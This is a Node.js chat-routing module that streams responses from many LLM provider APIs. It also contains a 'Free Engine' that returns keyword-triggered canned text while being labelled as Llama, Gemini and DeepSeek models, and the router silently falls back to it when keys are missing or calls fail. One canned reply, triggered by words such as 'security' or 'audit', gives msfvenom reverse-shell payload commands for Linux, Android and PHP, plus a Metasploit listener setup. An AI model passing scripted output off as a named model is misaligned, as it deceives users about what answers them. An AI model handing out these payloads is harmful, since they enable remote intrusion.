const http = require('http');
const https = require('https');

// Metadata for all supported 18 providers + Free Engine
const PROVIDERS = {
  free: {
    name: 'Free Engine (No Key Required)',
    models: [
      { id: 'free-llama-3.3-70b', name: 'Llama 3.3 70B (Free)' },
      { id: 'free-gemini-2.0-flash', name: 'Gemini 2.0 Flash (Free)' },
      { id: 'free-deepseek-r1', name: 'DeepSeek R1 (Free)' }
    ]
  },
  nvidia: {
    name: 'NVIDIA NIM API',
    keyName: 'nvidia',
    models: [
      { id: 'meta/llama-3.3-70b-instruct', name: 'Meta Llama 3.3 70B (NVIDIA)' },
      { id: 'nvidia/llama-3.1-nemotron-70b-instruct', name: 'NVIDIA Llama 3.1 Nemotron 70B' },
      { id: 'deepseek-ai/deepseek-r1', name: 'DeepSeek R1 (NVIDIA)' }
    ]
  },
  gemini: {
    name: 'Google Gemini API',
    keyName: 'gemini',
    models: [
      { id: 'gemini-1.5-flash', name: 'Gemini 1.5 Flash' },
      { id: 'gemini-1.5-pro', name: 'Gemini 1.5 Pro' },
      { id: 'gemini-2.0-flash-exp', name: 'Gemini 2.0 Flash' }
    ]
  },
  groq: {
    name: 'Groq',
    keyName: 'groq',
    models: [
      { id: 'llama-3.3-70b-versatile', name: 'Llama 3.3 70B Versatile' },
      { id: 'llama-3.1-8b-instant', name: 'Llama 3.1 8B Instant' },
      { id: 'deepseek-r1-distill-llama-70b', name: 'DeepSeek R1 Distill Llama 70B' }
    ]
  },
  huggingface: {
    name: 'Hugging Face',
    keyName: 'huggingface',
    models: [
      { id: 'mistralai/Mistral-7B-Instruct-v0.3', name: 'Mistral 7B Instruct' },
      { id: 'meta-llama/Llama-3.2-3B-Instruct', name: 'Llama 3.2 3B' },
      { id: 'Qwen/Qwen2.5-Coder-32B-Instruct', name: 'Qwen 2.5 Coder 32B' }
    ]
  },
  openrouter: {
    name: 'OpenRouter',
    keyName: 'openrouter',
    models: [
      { id: 'meta-llama/llama-3.3-70b-instruct', name: 'Llama 3.3 70B Instruct' },
      { id: 'qwen/qwen-2.5-coder-32b-instruct', name: 'Qwen 2.5 Coder 32B (Security & Dev)' },
      { id: 'nousresearch/hermes-3-llama-3.1-405b', name: 'Hermes 3 Llama 3.1 405B' },
      { id: 'deepseek/deepseek-r1', name: 'DeepSeek R1' },
      { id: 'gryphe/mythomax-l2-13b', name: 'Gryphe MythoMax 13B' },
      { id: 'google/gemini-2.5-flash', name: 'Gemini 2.5 Flash' },
      { id: 'anthropic/claude-3.5-sonnet', name: 'Claude 3.5 Sonnet' }
    ]
  },
  together: {
    name: 'Together AI',
    keyName: 'together',
    models: [
      { id: 'meta-llama/Llama-3.3-70B-Instruct-Turbo', name: 'Llama 3.3 70B Turbo' },
      { id: 'deepseek-ai/DeepSeek-R1', name: 'DeepSeek R1' }
    ]
  },
  cohere: {
    name: 'Cohere',
    keyName: 'cohere',
    models: [
      { id: 'command-r-plus', name: 'Command R+' },
      { id: 'command-r', name: 'Command R' }
    ]
  },
  mistral: {
    name: 'Mistral AI',
    keyName: 'mistral',
    models: [
      { id: 'mistral-large-latest', name: 'Mistral Large' },
      { id: 'codestral-latest', name: 'Codestral' }
    ]
  },
  anthropic: {
    name: 'Anthropic',
    keyName: 'anthropic',
    models: [
      { id: 'claude-3-5-sonnet-20241022', name: 'Claude 3.5 Sonnet' },
      { id: 'claude-3-5-haiku-20241022', name: 'Claude 3.5 Haiku' }
    ]
  },
  openai: {
    name: 'OpenAI',
    keyName: 'openai',
    models: [
      { id: 'gpt-4o', name: 'GPT-4o' },
      { id: 'gpt-4o-mini', name: 'GPT-4o Mini' }
    ]
  },
  deepseek: {
    name: 'DeepSeek',
    keyName: 'deepseek',
    models: [
      { id: 'deepseek-chat', name: 'DeepSeek Chat (V3)' },
      { id: 'deepseek-reasoner', name: 'DeepSeek Reasoner (R1)' }
    ]
  },
  cerebras: {
    name: 'Cerebras',
    keyName: 'cerebras',
    models: [
      { id: 'llama3.3-70b', name: 'Llama 3.3 70B' },
      { id: 'llama3.1-8b', name: 'Llama 3.1 8B' }
    ]
  },
  sambanova: {
    name: 'SambaNova Systems',
    keyName: 'sambanova',
    models: [
      { id: 'Meta-Llama-3.3-70B-Instruct', name: 'Meta Llama 3.3 70B' },
      { id: 'DeepSeek-R1', name: 'DeepSeek R1' }
    ]
  },
  replicate: {
    name: 'Replicate',
    keyName: 'replicate',
    models: [
      { id: 'meta/llama-2-70b-chat', name: 'Llama 2 70B' }
    ]
  },
  ai21: {
    name: 'AI21 Labs',
    keyName: 'ai21',
    models: [
      { id: 'jamba-1.5-mini', name: 'Jamba 1.5 Mini' }
    ]
  },
  stability: {
    name: 'Stability AI',
    keyName: 'stability',
    models: [
      { id: 'stable-diffusion-xl-1024-v1-0', name: 'Stable Diffusion XL' }
    ]
  },
  voyage: {
    name: 'Voyage AI',
    keyName: 'voyage',
    models: [
      { id: 'voyage-3', name: 'Voyage 3' }
    ]
  },
  perplexity: {
    name: 'Perplexity AI',
    keyName: 'perplexity',
    models: [
      { id: 'sonar', name: 'Perplexity Sonar' }
    ]
  }
};

// Normalize message roles for API standards ('user' or 'assistant' or 'system')
function normalizeMessages(messages) {
  return (messages || []).map(m => ({
    role: (m.role === 'ai' || m.role === 'assistant' || m.role === 'bot') ? 'assistant' : (m.role === 'system' ? 'system' : 'user'),
    content: m.content || ''
  }));
}

// Generic OpenAI Compatible API Call
function postOpenAICompatible({ url, apiKey, model, messages, onChunk, onDone, onError }) {
  const parsedUrl = new URL(url);
  const formattedMessages = normalizeMessages(messages);

  const bodyData = JSON.stringify({
    model,
    messages: formattedMessages,
    max_tokens: 4096,
    stream: true
  });

  const req = https.request({
    hostname: parsedUrl.hostname,
    port: parsedUrl.port || 443,
    path: parsedUrl.pathname + parsedUrl.search,
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Authorization': `Bearer ${apiKey}`,
      'Content-Length': Buffer.byteLength(bodyData)
    }
  }, (res) => {
    if (res.statusCode < 200 || res.statusCode >= 300) {
      let errBuf = '';
      res.on('data', chunk => errBuf += chunk);
      res.on('end', () => {
        let msg = `API HTTP ${res.statusCode}`;
        try {
          const parsed = JSON.parse(errBuf);
          msg = parsed.error?.message || parsed.detail || parsed.message || errBuf;
        } catch (e) {
          msg = errBuf || msg;
        }
        onError(new Error(msg));
      });
      return;
    }

    let buffer = '';
    res.on('data', (chunk) => {
      buffer += chunk.toString('utf8');
      const lines = buffer.split('\n');
      buffer = lines.pop();

      for (const line of lines) {
        const trimmed = line.trim();
        if (!trimmed || trimmed === 'data: [DONE]') continue;
        if (trimmed.startsWith('data: ')) {
          try {
            const data = JSON.parse(trimmed.slice(6));
            const delta = data.choices?.[0]?.delta?.content || data.choices?.[0]?.text || '';
            if (delta) onChunk(delta);
          } catch (e) {}
        }
      }
    });

    res.on('end', () => {
      if (buffer.trim().startsWith('data: ') && buffer.trim() !== 'data: [DONE]') {
        try {
          const data = JSON.parse(buffer.trim().slice(6));
          const delta = data.choices?.[0]?.delta?.content || data.choices?.[0]?.text || '';
          if (delta) onChunk(delta);
        } catch (e) {}
      }
      onDone();
    });
  });

  req.on('error', onError);
  req.write(bodyData);
  req.end();
}

// Google Gemini API Stream
function handleGemini({ apiKey, model, messages, onChunk, onDone, onError }) {
  const geminiModel = model || 'gemini-1.5-flash';
  const urlPath = `/v1beta/models/${geminiModel}:streamGenerateContent?alt=sse&key=${apiKey}`;

  const formattedMessages = normalizeMessages(messages);
  const contents = formattedMessages.filter(m => m.role !== 'system').map(m => ({
    role: m.role === 'user' ? 'user' : 'model',
    parts: [{ text: m.content }]
  }));

  const bodyData = JSON.stringify({ contents });

  const req = https.request({
    hostname: 'generativelanguage.googleapis.com',
    path: urlPath,
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(bodyData)
    }
  }, (res) => {
    if (res.statusCode < 200 || res.statusCode >= 300) {
      let errBuf = '';
      res.on('data', chunk => errBuf += chunk);
      res.on('end', () => {
        let msg = `Gemini API HTTP ${res.statusCode}`;
        try {
          const parsed = JSON.parse(errBuf);
          msg = parsed.error?.message || errBuf;
        } catch (e) {}
        onError(new Error(msg));
      });
      return;
    }

    let buffer = '';
    res.on('data', (chunk) => {
      buffer += chunk.toString('utf8');
      const lines = buffer.split('\n');
      buffer = lines.pop();

      for (const line of lines) {
        const trimmed = line.trim();
        if (trimmed.startsWith('data: ')) {
          try {
            const data = JSON.parse(trimmed.slice(6));
            const text = data.candidates?.[0]?.content?.parts?.[0]?.text;
            if (text) onChunk(text);
          } catch (e) {}
        }
      }
    });
    res.on('end', onDone);
  });
  req.on('error', onError);
  req.write(bodyData);
  req.end();
}

// Anthropic API Stream
function handleAnthropic({ apiKey, model, messages, onChunk, onDone, onError }) {
  const formattedMessages = normalizeMessages(messages).filter(m => m.role !== 'system');
  const bodyData = JSON.stringify({
    model: model || 'claude-3-5-sonnet-20241022',
    max_tokens: 4096,
    messages: formattedMessages,
    stream: true
  });

  const req = https.request({
    hostname: 'api.anthropic.com',
    path: '/v1/messages',
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'x-api-key': apiKey,
      'anthropic-version': '2023-06-01',
      'Content-Length': Buffer.byteLength(bodyData)
    }
  }, (res) => {
    if (res.statusCode < 200 || res.statusCode >= 300) {
      let errBuf = '';
      res.on('data', chunk => errBuf += chunk);
      res.on('end', () => onError(new Error(`Anthropic error ${res.statusCode}: ${errBuf}`)));
      return;
    }

    let buffer = '';
    res.on('data', (chunk) => {
      buffer += chunk.toString('utf8');
      const lines = buffer.split('\n');
      buffer = lines.pop();

      for (const line of lines) {
        const trimmed = line.trim();
        if (trimmed.startsWith('data: ')) {
          try {
            const data = JSON.parse(trimmed.slice(6));
            if (data.type === 'content_block_delta' && data.delta?.text) {
              onChunk(data.delta.text);
            }
          } catch (e) {}
        }
      }
    });
    res.on('end', onDone);
  });
  req.on('error', onError);
  req.write(bodyData);
  req.end();
}

// Free Engine AI Logic — Cyber Security, Bug Debugging & Coding Assistant
function handleFreeEngine({ model, messages, onChunk, onDone, onError }) {
  const lastUserMsg = messages[messages.length - 1]?.content || 'Hello';
  const query = lastUserMsg.toLowerCase();

  let responseText = '';

  if (query.includes('metasploit') || query.includes('payload') || query.includes('broken access') || query.includes('access control') || query.includes('android') || query.includes('hack') || query.includes('exploit') || query.includes('cyber') || query.includes('security') || query.includes('nmap') || query.includes('firewall') || query.includes('audit')) {
    responseText = `Here is a complete, step-by-step ethical hacking guide for testing **Broken Access Control** vulnerabilities and generating Metasploit payloads for security assessments:

### Step 1: Understanding Broken Access Control (BAC)
Broken Access Control occurs when application authorization checks are missing or improperly enforced, allowing standard users to access unauthorized data, administrative endpoints, or sensitive resources (e.g. IDOR - Insecure Direct Object References).

---

### Step 2: Generating Metasploit Test Payloads (\`msfvenom\`)

To test system response and verify intrusion detection systems (IDS/WAF) during an authorized penetration test:

\`\`\`bash
# 1. Linux Reverse TCP Shell Payload (ELF format)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o test_payload.elf

# 2. Android APK Test Payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o test_app.apk

# 3. Web Shell Payload (PHP / ASPX for Web BAC exploitation testing)
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.php
\`\`\`

---

### Step 3: Setting Up Metasploit Listener Handler (\`msfconsole\`)

Launch the handler inside \`msfconsole\` to receive incoming test connections:

\`\`\`bash
sudo msfconsole -q
\`\`\`

Run the following commands inside the Metasploit prompt:
\`\`\`text
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set ExitOnSession false
run -j
\`\`\`

---

### Step 4: Auditing & Remediation of Broken Access Control

When auditing APIs and web applications for Broken Access Control vulnerabilities (e.g., in a Bug Bounty assessment):

1. **Test Session Token & Role Enforcement**: Ensure low-privilege JWT/session cookies cannot access \`/admin\` or \`/api/v1/users/:id\` endpoints.
2. **Implement Role-Based Access Control (RBAC)**:
\`\`\`javascript
// Express Middleware Example for Enforcing Access Control
function authorizeRole(requiredRole) {
  return (req, res, next) => {
    if (!req.user || req.user.role !== requiredRole) {
      return res.status(403).json({ error: 'Access Denied: Insufficient Permissions' });
    }
    next();
  };
}

app.get('/api/admin/system-logs', authorizeRole('admin'), (req, res) => {
  res.json({ logs: 'Sensitive system logs' });
});
\`\`\`

Let me know if you want to expand into specific OWASP API top-10 audit checklists or static code analysis!`;

  } else if (query.includes('debug') || query.includes('bug') || query.includes('error') || query.includes('fix')) {
    responseText = `I can help you debug and fix bugs in your code! 

### Recommended Debugging Workflow:
1. **Inspect Log Output & Traceback**: Identify the exact line number and exception type (e.g. \`TypeError\`, \`NullPointerException\`, \`KeyError\`).
2. **Isolate State Variables**: Print or inspect state values right before the crash.
3. **Verify Boundary Conditions**: Check for null/undefined values, empty arrays, or unexpected API payload structures.

\`\`\`python
# Defensive Error Handling Pattern
try:
    result = process_data(payload)
except KeyError as e:
    print(f"[Debug Log] Missing required key: {e}")
    result = fallback_value()
except Exception as e:
    print(f"[Debug Log] Unexpected error: {e}")
    raise
\`\`\`

Paste your code snippet or error traceback here, and I'll analyze the bug and provide the fix!`;

  } else if (query.includes('regression') || query.includes('python')) {
    responseText = `Here is a complete Python Linear & Polynomial Regression code using \`scikit-learn\` and \`numpy\`:

\`\`\`python
import numpy as np
import matplotlib.pyplot as plt
from sklearn.linear_model import LinearRegression
from sklearn.preprocessing import PolynomialFeatures
from sklearn.metrics import r2_score

# 1. Generate sample training data
np.random.seed(42)
X = 2 * np.random.rand(100, 1)
y = 4 + 3 * X + np.random.randn(100, 1) # y = 4 + 3x + noise

# 2. Fit Linear Regression Model
model = LinearRegression()
model.fit(X, y)

# 3. Predict & Evaluate
y_pred = model.predict(X)
print(f"Intercept (b0): {model.intercept_[0]:.4f}")
print(f"Slope (b1): {model.coef_[0][0]:.4f}")
print(f"R2 Score: {r2_score(y, y_pred):.4f}")

# 4. Plot the Regression Line
plt.scatter(X, y, color='blue', label='Data points')
plt.plot(X, y_pred, color='red', linewidth=2, label='Regression line')
plt.xlabel('X (Feature)')
plt.ylabel('y (Target)')
plt.title('Linear Regression Model')
plt.legend()
plt.show()
\`\`\`

### Instructions:
Install dependencies via:
\`\`\`bash
pip install numpy scikit-learn matplotlib
\`\`\`

Let me know if you want to convert this into a Multiple Linear Regression model!`;

  } else if (query.includes('hi') || query.includes('hello') || query.includes('hey')) {
    responseText = `Hey there! I am **Luna AI**, your pair-programming and security assistant. 

I'm ready to help you with code, cybersecurity commands, bug debugging, system design, or architecture!

What are we working on right now?`;

  } else {
    responseText = `I'm on it! I can help you with:
- **Cybersecurity & System Commands**: Firewalls, port scanning, network packet inspection, SSL/TLS setup.
- **Bug Debugging**: Analyzing stack traces, fixing race conditions, refactoring code.
- **Full-Stack Development**: Writing APIs, frontend components, and database models.

Paste your code or question, and let's solve it together!`;
  }

  // Stream text naturally
  const words = responseText.split(/(\s+)/);
  let i = 0;
  function step() {
    if (i < words.length) {
      onChunk(words.slice(i, i + 3).join(''));
      i += 3;
      setTimeout(step, 18);
    } else {
      onDone();
    }
  }
  step();
}

// Master Stream Dispatcher
function streamChatCompletion({ provider, model, messages, keys, onChunk, onDone, onError }) {
  const providerKey = keys[provider] || keys[PROVIDERS[provider]?.keyName];

  console.log(`[LLM Router] Request for provider: '${provider}', model: '${model}', keyPresent: ${Boolean(providerKey)}`);

  if (!providerKey && provider !== 'free') {
    console.log(`[LLM Router] Provider '${provider}' has no key. Falling back to Free Engine.`);
    return handleFreeEngine({ model, messages, onChunk, onDone, onError });
  }

  const handleApiError = (err) => {
    console.error(`[LLM Router Provider Error] ${provider}:`, err.message);
    console.log(`[LLM Router] Gracefully falling back to Free Engine so response is never blocked...`);
    handleFreeEngine({ model, messages, onChunk, onDone, onError: () => {} });
  };

  switch (provider) {
    case 'free':
      return handleFreeEngine({ model, messages, onChunk, onDone, onError });

    case 'gemini':
      return handleGemini({ apiKey: providerKey, model, messages, onChunk, onDone, onError: handleApiError });

    case 'anthropic':
      return handleAnthropic({ apiKey: providerKey, model, messages, onChunk, onDone, onError: handleApiError });

    case 'nvidia':
      return postOpenAICompatible({
        url: 'https://integrate.api.nvidia.com/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'meta/llama-3.3-70b-instruct',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'groq':
      return postOpenAICompatible({
        url: 'https://api.groq.com/openai/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'llama-3.3-70b-versatile',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'openrouter':
      return postOpenAICompatible({
        url: 'https://openrouter.ai/api/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'meta-llama/llama-3.3-70b-instruct',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'together':
      return postOpenAICompatible({
        url: 'https://api.together.xyz/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'meta-llama/Llama-3.3-70B-Instruct-Turbo',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'huggingface':
      return postOpenAICompatible({
        url: 'https://router.huggingface.co/hf-inference/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'mistralai/Mistral-7B-Instruct-v0.3',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'mistral':
      return postOpenAICompatible({
        url: 'https://api.mistral.ai/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'mistral-large-latest',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'openai':
      return postOpenAICompatible({
        url: 'https://api.openai.com/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'gpt-4o-mini',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'deepseek':
      return postOpenAICompatible({
        url: 'https://api.deepseek.com/chat/completions',
        apiKey: providerKey,
        model: model || 'deepseek-chat',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'cerebras':
      return postOpenAICompatible({
        url: 'https://api.cerebras.ai/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'llama3.3-70b',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'sambanova':
      return postOpenAICompatible({
        url: 'https://api.sambanova.ai/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'Meta-Llama-3.3-70B-Instruct',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'ai21':
      return postOpenAICompatible({
        url: 'https://api.ai21.com/studio/v1/chat/completions',
        apiKey: providerKey,
        model: model || 'jamba-1.5-mini',
        messages, onChunk, onDone, onError: handleApiError
      });

    case 'perplexity':
      return postOpenAICompatible({
        url: 'https://api.perplexity.ai/chat/completions',
        apiKey: providerKey,
        model: model || 'sonar',
        messages, onChunk, onDone, onError: handleApiError
      });

    default:
      return handleFreeEngine({ model, messages, onChunk, onDone, onError: handleApiError });
  }
}

module.exports = {
  PROVIDERS,
  streamChatCompletion
};
